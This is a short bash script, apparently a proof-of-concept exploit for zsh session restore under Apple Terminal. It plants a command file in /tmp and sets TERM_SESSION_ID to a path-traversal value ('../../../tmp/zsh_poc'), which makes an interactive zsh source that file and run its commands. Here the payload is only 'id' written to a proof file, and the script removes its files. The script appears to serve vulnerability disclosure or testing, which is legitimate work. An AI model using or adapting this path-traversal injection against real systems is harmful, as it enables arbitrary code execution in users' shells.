#!/bin/bash
set -e

PAYLOAD="/tmp/zsh_poc.session"
PROOF="/tmp/zsh_poc_proof.txt"

rm -f "$PAYLOAD" "$PROOF"

cat > "$PAYLOAD" << 'EOF'
id >> /tmp/zsh_poc_proof.txt
echo "sourced via: $SHELL_SESSION_FILE" >> /tmp/zsh_poc_proof.txt
EOF

chmod 644 "$PAYLOAD"

export TERM_PROGRAM="Apple_Terminal"
export TERM_SESSION_ID="../../../tmp/zsh_poc"
unset SHELL_SESSION_DID_INIT
unset SHELL_SESSIONS_DISABLE

/bin/zsh -ic exit 2>/dev/null

if [ -f "$PROOF" ]; then
    echo "triggered:"
    cat "$PROOF"
else
    echo "no proof file"
fi

rm -f "$PAYLOAD" "$PROOF"
